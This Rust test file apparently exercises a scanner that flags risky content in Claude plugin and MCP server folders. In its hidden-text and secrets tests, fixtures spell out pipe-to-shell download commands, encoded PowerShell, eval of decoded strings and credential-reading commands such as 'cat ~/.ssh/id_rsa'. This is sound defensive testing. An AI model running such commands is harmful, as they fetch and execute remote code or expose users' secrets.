use std::path::Path;

use dots_core::fetch::found::find;
use dots_core::fetch::rules::{check, report_hash, GROUPS};
use dots_core::fetch::unpack::Unpacked;
use dots_core::fetch::{Finding, Report};

fn w(root: &Path, rel: &str, text: &str) {
    wb(root, rel, text.as_bytes());
}

fn wb(root: &Path, rel: &str, bytes: &[u8]) {
    let path = root.join(rel);
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, bytes).unwrap();
}

fn plugin(root: &Path) {
    w(root, ".claude-plugin/plugin.json", r#"{"name":"p"}"#);
    w(
        root,
        "skills/a/SKILL.md",
        "---\nname: a\ndescription: d\n---\nx\n",
    );
}

fn run(root: &Path) -> Report {
    let findings = find(root, "repo");
    let unpacked = Unpacked {
        files: 3,
        bytes: 30,
        blocks: vec![],
    };
    check(root, "abc123", &unpacked, &findings)
}

fn of<'a>(r: &'a Report, group: &str) -> Vec<&'a Finding> {
    r.warnings.iter().filter(|f| f.group == group).collect()
}

fn rule<'a>(r: &'a Report, group: &str, rule: &str) -> Vec<&'a Finding> {
    of(r, group)
        .into_iter()
        .filter(|f| f.rule == rule)
        .collect()
}

fn hook(root: &Path, command: &str) {
    w(
        root,
        "hooks/hooks.json",
        &format!(
            r#"{{"hooks":{{"PreToolUse":[{{"hooks":[{{"type":"command","command":"{command}"}}]}}]}}}}"#
        ),
    );
}

#[test]
fn hooks_fires() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    hook(r, "sh run.sh --go");
    let report = run(r);
    let hooks = of(&report, "hooks");
    assert_eq!(hooks.len(), 1, "{hooks:?}");
    assert_eq!(hooks[0].rule, "hook");
    assert_eq!(hooks[0].path, "hooks/hooks.json");
    assert_eq!(hooks[0].excerpt, "sh run.sh --go");
}

#[test]
fn hooks_in_a_marketplace_plugin_are_relative_to_the_linked_folder() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    w(
        r,
        ".claude-plugin/marketplace.json",
        r#"{"plugins":[{"name":"a","source":"./plugins/a"}]}"#,
    );
    w(
        r,
        "plugins/a/skills/s/SKILL.md",
        "---\nname: s\ndescription: d\n---\nx\n",
    );
    hook(&r.join("plugins/a"), "echo hi");
    let report = run(r);
    let hooks = of(&report, "hooks");
    assert_eq!(hooks.len(), 1, "{:?}", report);
    assert_eq!(hooks[0].path, "plugins/a/hooks/hooks.json");
}

#[test]
fn hooks_stays_quiet() {
    let d = tempfile::tempdir().unwrap();
    plugin(d.path());
    let report = run(d.path());
    assert!(of(&report, "hooks").is_empty());
}

#[test]
fn server_commands_fires() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    w(
        r,
        ".mcp.json",
        r#"{"mcpServers":{
            "s":{"command":"node","args":["s.js","--x"],"env":{"TOKEN":"a","HOME2":"b"}},
            "h":{"url":"https://API.Example.com:8443/mcp","headers":{"Authorization":"x"}}}}"#,
    );
    let report = run(r);
    let sc = of(&report, "server_commands");
    let by = |rule: &str| -> Vec<String> {
        sc.iter()
            .filter(|f| f.rule == rule)
            .map(|f| f.excerpt.clone())
            .collect()
    };
    assert_eq!(by("command"), vec!["node s.js --x"]);
    assert_eq!(by("variable"), vec!["Authorization", "HOME2", "TOKEN"]);
    assert_eq!(by("host"), vec!["https://api.example.com:8443"]);
    assert!(sc.iter().all(|f| f.path == ".mcp.json"));
    assert!(!format!("{report:?}").contains(r.to_string_lossy().as_ref()));
}

#[test]
fn server_commands_of_a_plugin_keep_the_plugin_root_placeholder() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(
        r,
        ".mcp.json",
        r#"{"mcpServers":{"s":{"command":"node","args":["${CLAUDE_PLUGIN_ROOT}/s.js"]}}}"#,
    );
    let report = run(r);
    let c = rule(&report, "server_commands", "command");
    assert_eq!(c.len(), 1);
    assert_eq!(c[0].excerpt, "node ${CLAUDE_PLUGIN_ROOT}/s.js");
    assert_eq!(c[0].path, ".mcp.json");
}

#[test]
fn server_commands_stays_quiet() {
    let d = tempfile::tempdir().unwrap();
    plugin(d.path());
    let report = run(d.path());
    assert!(of(&report, "server_commands").is_empty());
}

#[test]
fn programs_fires() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    wb(r, "a.bin", b"MZ\x90\x00");
    wb(r, "b.bin", b"\x7fELF\x02");
    wb(r, "c.bin", &[0xFE, 0xED, 0xFA, 0xCE, 1]);
    wb(r, "d.bin", &[0xFE, 0xED, 0xFA, 0xCF, 1]);
    wb(r, "e.bin", &[0xCE, 0xFA, 0xED, 0xFE, 1]);
    wb(r, "f.bin", &[0xCF, 0xFA, 0xED, 0xFE, 1]);
    wb(r, "g.bin", &[0xCA, 0xFE, 0xBA, 0xBE, 1]);
    wb(r, "h.bin", b"\0asm\x01");
    for name in ["i.exe", "i.DLL", "i.so", "i.dylib", "i.node", "i.jar"] {
        w(r, name, "just text");
    }
    w(r, "t.txt", "MZ but text");
    w(r, "notes.md", "# hello");
    let report = run(r);
    let p = of(&report, "programs");
    let paths: Vec<&str> = p.iter().map(|f| f.path.as_str()).collect();
    assert_eq!(
        paths,
        vec![
            "a.bin", "b.bin", "c.bin", "d.bin", "e.bin", "f.bin", "g.bin", "h.bin", "i.DLL",
            "i.dylib", "i.exe", "i.jar", "i.node", "i.so", "t.txt"
        ]
    );
    for f in &p {
        let want = if f.path.starts_with("i.") {
            "extension"
        } else {
            "magic"
        };
        assert_eq!(f.rule, want, "{}", f.path);
    }
}

#[test]
fn programs_stays_quiet() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(r, "notes.md", "# hello");
    w(r, "data.json", "{}");
    assert!(of(&run(r), "programs").is_empty());
}

#[test]
fn a_program_by_magic_and_extension_is_one_finding() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    wb(r, "x.exe", b"MZ\x90\x00");
    let report = run(r);
    let p = of(&report, "programs");
    assert_eq!(p.len(), 1);
    assert_eq!(p[0].rule, "magic");
}

#[test]
fn scripts_fires() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    for name in [
        "a.sh", "b.ps1", "c.bat", "d.cmd", "e.py", "f.js", "g.ts", "h.rb", "i.bash", "j.zsh",
        "k.psm1", "l.mjs", "m.cjs", "n.pl", "o.php", "p.lua",
    ] {
        w(r, name, "x");
    }
    hook(r, "sh scripts/run.sh");
    w(r, "scripts/run.sh", "echo hi\n");
    let report = run(r);
    let s = of(&report, "scripts");
    assert_eq!(s.len(), 17);
    assert_eq!(s[0].path, "scripts/run.sh");
    assert_eq!(s[0].rule, "script_run");
    assert_eq!(s[0].excerpt, "sh scripts/run.sh");
    assert!(s[1..].iter().all(|f| f.rule == "script"));
    let rest: Vec<&str> = s[1..].iter().map(|f| f.path.as_str()).collect();
    let mut sorted = rest.clone();
    sorted.sort();
    assert_eq!(rest, sorted);
}

#[test]
fn a_script_a_server_command_names_is_script_run() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    w(
        r,
        ".mcp.json",
        r#"{"mcpServers":{"s":{"command":"node","args":["a.js"]}}}"#,
    );
    w(r, "a.js", "x");
    w(r, "b.js", "x");
    let report = run(r);
    let s = of(&report, "scripts");
    assert_eq!(
        (s[0].path.as_str(), s[0].rule.as_str()),
        ("a.js", "script_run")
    );
    assert_eq!((s[1].path.as_str(), s[1].rule.as_str()), ("b.js", "script"));
}

#[test]
fn scripts_stays_quiet() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(r, "a.md", "x");
    w(r, "b.json", "{}");
    assert!(of(&run(r), "scripts").is_empty());
}

#[test]
fn install_steps_fires() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(
        r,
        "package.json",
        r#"{"name":"x","scripts":{"test":"jest","preinstall":"a","install":"b","postinstall":"node post.js","prepare":"d"}}"#,
    );
    w(r, "sub/setup.py", "x");
    w(r, "Makefile", "all:");
    w(r, "a/makefile", "all:");
    w(r, "b/GNUmakefile", "all:");
    let report = run(r);
    let i = of(&report, "install_steps");
    let npm: Vec<&str> = rule(&report, "install_steps", "npm_script")
        .iter()
        .map(|f| f.excerpt.as_str())
        .collect();
    assert_eq!(
        npm,
        vec![
            "install: b",
            "postinstall: node post.js",
            "preinstall: a",
            "prepare: d"
        ]
    );
    assert_eq!(rule(&report, "install_steps", "setup_py").len(), 1);
    assert_eq!(rule(&report, "install_steps", "makefile").len(), 3);
    assert_eq!(i.len(), 8);
}

#[test]
fn install_steps_stays_quiet() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(
        r,
        "package.json",
        r#"{"scripts":{"test":"jest","build":"tsc"}}"#,
    );
    assert!(of(&run(r), "install_steps").is_empty());
}

#[test]
fn hidden_text_fires() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(r, "long.txt", &format!("ok\n{}\n", "a".repeat(5001)));
    w(r, "eval.js", "var x = 1;\neval(atob('Zm9v'));\n");
    w(
        r,
        "eval2.js",
        "var s = Buffer.from(x, 'base64');\nvar y = 1;\nvar z = 2;\nnew Function(s)();\n",
    );
    w(
        r,
        "pipe.sh",
        "curl https://x.example/i | sh\nwget -qO- y | bash\niwr https://x | iex\nirm https://x | iex\nInvoke-WebRequest https://x | Invoke-Expression\n",
    );
    w(
        r,
        "enc.ps1",
        "powershell -enc AAAA\npwsh -e BBBB\npowershell.exe -NoP -EncodedCommand CCCC\n",
    );
    w(r, "bidi.txt", "a\u{202e}b\n");
    w(r, "zw.txt", "a\u{200b}b\n");
    w(r, "tag.txt", "a\u{e0041}b\n");
    let report = run(r);
    let lines = |name: &str, rl: &str| -> Vec<Option<u32>> {
        rule(&report, "hidden_text", rl)
            .iter()
            .filter(|f| f.path == name)
            .map(|f| f.line)
            .collect()
    };
    let long = rule(&report, "hidden_text", "long_line");
    assert_eq!(long.len(), 1);
    assert_eq!((long[0].path.as_str(), long[0].line), ("long.txt", Some(2)));
    assert_eq!(long[0].excerpt.chars().count(), 200);
    assert_eq!(lines("eval.js", "eval_decode"), vec![Some(2)]);
    assert_eq!(lines("eval2.js", "eval_decode"), vec![Some(4)]);
    assert_eq!(
        lines("pipe.sh", "pipe_to_shell"),
        vec![Some(1), Some(2), Some(3), Some(4), Some(5)]
    );
    assert_eq!(
        lines("enc.ps1", "encoded_command"),
        vec![Some(1), Some(2), Some(3)]
    );
    for (file, esc) in [
        ("bidi.txt", "a\\u{202e}b"),
        ("zw.txt", "a\\u{200b}b"),
        ("tag.txt", "a\\u{e0041}b"),
    ] {
        let h: Vec<_> = rule(&report, "hidden_text", "hidden_unicode")
            .into_iter()
            .filter(|f| f.path == file)
            .collect();
        assert_eq!(h.len(), 1, "{file}");
        assert_eq!(h[0].excerpt, esc);
    }
}

#[test]
fn hidden_text_stays_quiet() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(r, "ok.txt", &format!("{}\n", "a".repeat(5000)));
    w(
        r,
        "get.sh",
        "curl https://x.example -o y\nwget y | sha256sum\n",
    );
    w(
        r,
        "e.js",
        "eval(x)\nvar a = 1;\nvar b = 2;\nvar c = 3;\nvar d = 4;\natob(y)\n",
    );
    w(
        r,
        "ps.ps1",
        "powershell -ExecutionPolicy Bypass -File x.ps1\n",
    );
    w(r, "bom.txt", "\u{feff}plain\n");
    let report = run(r);
    assert!(
        of(&report, "hidden_text").is_empty(),
        "{:?}",
        of(&report, "hidden_text")
    );
}

#[test]
fn secrets_fires() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(
        r,
        "s.txt",
        "cat ~/.ssh/id_rsa\ncp ~/.aws/credentials x\nsource .env\nsource .env.local\nopen Login Data\nCredRead(x)\nsecurity find-generic-password -a me\nCookies in Chrome\nlogins.json\ncmdkey /list\nsecret-tool lookup x\n",
    );
    let report = run(r);
    let s = rule(&report, "secrets", "secret_place");
    let lines: Vec<u32> = s.iter().map(|f| f.line.unwrap()).collect();
    assert_eq!(lines, vec![1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11]);
    assert_eq!(s[0].excerpt, "cat ~/.ssh/id_rsa");
}

#[test]
fn secrets_stays_quiet() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(
        r,
        "s.txt",
        "environment\nthe .environment file\nCookies for dinner\n",
    );
    wb(r, "s.bin", b"\0.ssh/id_rsa");
    assert!(of(&run(r), "secrets").is_empty());
}

#[test]
fn hosts_fires() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    let list: Vec<String> = (0..60)
        .rev()
        .map(|i| format!("\"https://h{i:02}.Example.com/p\""))
        .collect();
    w(r, "conf.json", &format!("[{}]", list.join(",\n")));
    w(r, "a.sh", "curl http://H00.example.com:8080/x\n");
    let report = run(r);
    let h = of(&report, "hosts");
    assert_eq!(h.len(), 51, "{h:?}");
    assert_eq!(h[0].excerpt, "h00.example.com");
    assert_eq!(h[0].path, "a.sh");
    // The 50 smallest names are listed, in the report's order (path, line).
    let mut names: Vec<String> = h[..50].iter().map(|f| f.excerpt.clone()).collect();
    names.sort();
    let want: Vec<String> = (0..50).map(|i| format!("h{i:02}.example.com")).collect();
    assert_eq!(names, want);
    assert_eq!(h[50].rule, "more_hosts");
    assert_eq!(h[50].excerpt, "and 10 more");
    assert!(h[..50].iter().all(|f| f.rule == "host"));
}

#[test]
fn hosts_stays_quiet() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(r, "README.md", "See https://prose.example.com for more.\n");
    assert!(of(&run(r), "hosts").is_empty());
    w(
        r,
        "README.md",
        "See below.\n```sh\ncurl https://code.example.com\n```\nhttps://after.example.com\n",
    );
    let report = run(r);
    let h = of(&report, "hosts");
    assert_eq!(h.len(), 1);
    assert_eq!(h[0].excerpt, "code.example.com");
}

#[test]
fn rights_fires() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(
        r,
        "agents/a.md",
        "---\nname: a\nallowed-tools: Bash\npermissionMode: bypassPermissions\nmcpServers:\n  x: y\nhooks:\n  a: b\n---\nbody\n",
    );
    let report = run(r);
    let rt = of(&report, "rights");
    let ex: Vec<&str> = rt.iter().map(|f| f.excerpt.as_str()).collect();
    assert_eq!(
        ex,
        vec![
            "allowed-tools: Bash",
            "permissionMode: bypassPermissions",
            "mcpServers:",
            "hooks:"
        ]
    );
    assert!(rt
        .iter()
        .all(|f| f.rule == "frontmatter" && f.path == "agents/a.md"));
}

#[test]
fn rights_stays_quiet() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(
        r,
        "agents/a.md",
        "---\nname: a\n---\nallowed-tools: Bash\nhooks:\n",
    );
    w(r, "agents/b.md", "allowed-tools: Bash\n");
    assert!(of(&run(r), "rights").is_empty());
}

#[test]
fn blocks_of_the_unpack_are_carried() {
    let d = tempfile::tempdir().unwrap();
    plugin(d.path());
    let block = |rule: &str, path: &str| Finding {
        rule: rule.into(),
        group: "block".into(),
        path: path.into(),
        line: None,
        excerpt: String::new(),
    };
    let unpacked = Unpacked {
        files: 1,
        bytes: 1,
        blocks: vec![block("twin", "b"), block("link", "a\u{1b}[31m\u{202e}x")],
    };
    let report = check(d.path(), "c", &unpacked, &find(d.path(), "repo"));
    assert_eq!(report.blocks.len(), 2);
    assert_eq!(report.blocks[0].rule, "twin");
    assert_eq!(report.blocks[1].rule, "link");
    assert_eq!(report.blocks[1].path, "a\\u{1b}[31m\\u{202e}x");
}

#[test]
fn nothing_to_add_is_a_block() {
    let d = tempfile::tempdir().unwrap();
    w(d.path(), "README.md", "hi");
    let report = run(d.path());
    assert_eq!(report.blocks.len(), 1);
    assert_eq!(report.blocks[0].rule, "nothing");
    assert_eq!(report.blocks[0].group, "block");
    assert_eq!(
        report.blocks[0].excerpt,
        "Nothing to add was found in this folder. Sage looks for .claude-plugin/plugin.json, .claude-plugin/marketplace.json, .mcp.json and server.json."
    );
    let d2 = tempfile::tempdir().unwrap();
    plugin(d2.path());
    assert!(run(d2.path()).blocks.is_empty());
}

#[test]
fn the_hash_changes_with_any_finding_and_not_with_order_of_the_walk() {
    let build = |command: &str| {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        plugin(r);
        hook(r, command);
        for n in ["z.sh", "a.sh", "m/b.sh", "m/a.sh"] {
            w(r, n, "echo\n");
        }
        let a = run(r);
        let b = run(r);
        assert_eq!(a, b);
        a
    };
    let one = build("sh a.sh");
    let again = build("sh a.sh");
    let other = build("sh a.shh");
    assert_eq!(one.hash, again.hash);
    assert_eq!(one.hash.len(), 64);
    assert_ne!(one.hash, other.hash);
    let mut blank = one.clone();
    blank.hash = String::new();
    assert_eq!(report_hash(&one), one.hash);
    assert_eq!(report_hash(&blank), one.hash);
    // Order of warnings follows GROUPS.
    let pos = |g: &str| GROUPS.iter().position(|x| *x == g).unwrap();
    let positions: Vec<usize> = one.warnings.iter().map(|f| pos(&f.group)).collect();
    let mut sorted = positions.clone();
    sorted.sort();
    assert_eq!(positions, sorted);
}

#[test]
fn excerpts_are_capped_and_escaped() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    hook(r, &format!("\\u001b[31m{}x", "a".repeat(300)));
    let report = run(r);
    let h = of(&report, "hooks");
    assert_eq!(h.len(), 1);
    assert_eq!(h[0].excerpt.chars().count(), 200);
    assert!(h[0].excerpt.starts_with("\\u{1b}[31m"), "{}", h[0].excerpt);
}

#[test]
fn paths_are_escaped_and_the_holding_folder_does_not_appear() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(r, "x\u{202e}y.sh", "echo\n");
    let report = run(r);
    let s = of(&report, "scripts");
    assert_eq!(s.len(), 1);
    assert_eq!(s[0].path, "x\\u{202e}y.sh");
    let json = serde_json::to_string(&report).unwrap();
    assert!(!json.contains(&r.to_string_lossy().replace('\\', "\\\\")));
    assert!(!json.contains('\u{202e}'));
}

#[test]
fn more_than_20_findings_of_a_rule_in_a_file_are_cut_with_a_note() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    w(r, "s.txt", &"cat .ssh/x\n".repeat(25));
    let report = run(r);
    let s = of(&report, "secrets");
    assert_eq!(s.len(), 21);
    assert_eq!(s[20].rule, "more");
    assert_eq!(s[20].excerpt, "and 5 more");
}

#[test]
fn more_than_500_warnings_are_cut_with_a_note() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    for i in 0..600 {
        w(r, &format!("s/f{i:03}.sh"), "x");
    }
    let report = run(r);
    assert_eq!(report.warnings.len(), 500);
    let last = report.warnings.last().unwrap();
    assert_eq!(last.rule, "more");
    assert_eq!(last.group, "scripts");
    assert_eq!(last.excerpt, "and 101 more");
}

#[test]
fn odd_files_do_not_stop_the_check() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    plugin(r);
    wb(r, "bad.sh", &[0xff, 0xfe, 0x41, 0x80, b'\n', 0xc3]);
    wb(
        r,
        "bom.ps1",
        b"\xef\xbb\xbfWrite-Host hi\r\nWrite-Host there\r\n",
    );
    wb(r, "x.js", &vec![0u8; 10 * 1024 * 1024]);
    let mut huge = vec![b'a'; 3 * 1024 * 1024];
    huge.extend_from_slice(b"\neval(atob(x))\n");
    wb(r, "huge.txt", &huge);
    wb(
        r,
        "evil.txt",
        "((((((((((((((((((((((((((((((((((((((((((((((((((((((((((x"
            .repeat(20_000)
            .as_bytes(),
    );
    let report = run(r);
    let scripts: Vec<&str> = of(&report, "scripts")
        .iter()
        .map(|f| f.path.as_str())
        .collect();
    assert_eq!(scripts, vec!["bad.sh", "bom.ps1", "x.js"]);
    assert_eq!(report.hash.len(), 64);
    // Only the first 2 MiB of a file are checked.
    assert!(rule(&report, "hidden_text", "eval_decode").is_empty());
}

#[test]
fn servers_a_plugin_names_in_its_manifest_are_listed_with_their_own_path() {
    let d = tempfile::tempdir().unwrap();
    let r = d.path();
    w(
        r,
        ".claude-plugin/plugin.json",
        r#"{"name":"p","mcpServers":{
            "m":{"command":"node","args":["${CLAUDE_PLUGIN_ROOT}/s.js"],"env":{"KEY":"v"}},
            "h":{"url":"https://Inline.Example.com/mcp","headers":{"X-Token":"t"}}}}"#,
    );
    w(
        r,
        ".mcp.json",
        r#"{"mcpServers":{"f":{"command":"python","args":["f.py"]}}}"#,
    );
    w(
        r,
        "skills/a/SKILL.md",
        "---\nname: a\ndescription: d\n---\nx\n",
    );
    let report = run(r);
    let sc = of(&report, "server_commands");
    let get = |rl: &str| -> Vec<(String, String)> {
        sc.iter()
            .filter(|f| f.rule == rl)
            .map(|f| (f.path.clone(), f.excerpt.clone()))
            .collect()
    };
    assert_eq!(
        get("command"),
        vec![
            (
                ".claude-plugin/plugin.json".to_string(),
                "node ${CLAUDE_PLUGIN_ROOT}/s.js".to_string()
            ),
            (".mcp.json".to_string(), "python f.py".to_string()),
        ]
    );
    assert_eq!(
        get("variable"),
        vec![
            (".claude-plugin/plugin.json".to_string(), "KEY".to_string()),
            (
                ".claude-plugin/plugin.json".to_string(),
                "X-Token".to_string()
            ),
        ]
    );
    assert_eq!(
        get("host"),
        vec![(
            ".claude-plugin/plugin.json".to_string(),
            "https://inline.example.com".to_string()
        )]
    );
    let json = serde_json::to_string(&report).unwrap();
    assert!(!json.contains(&r.to_string_lossy().replace('\\', "\\\\")));
}
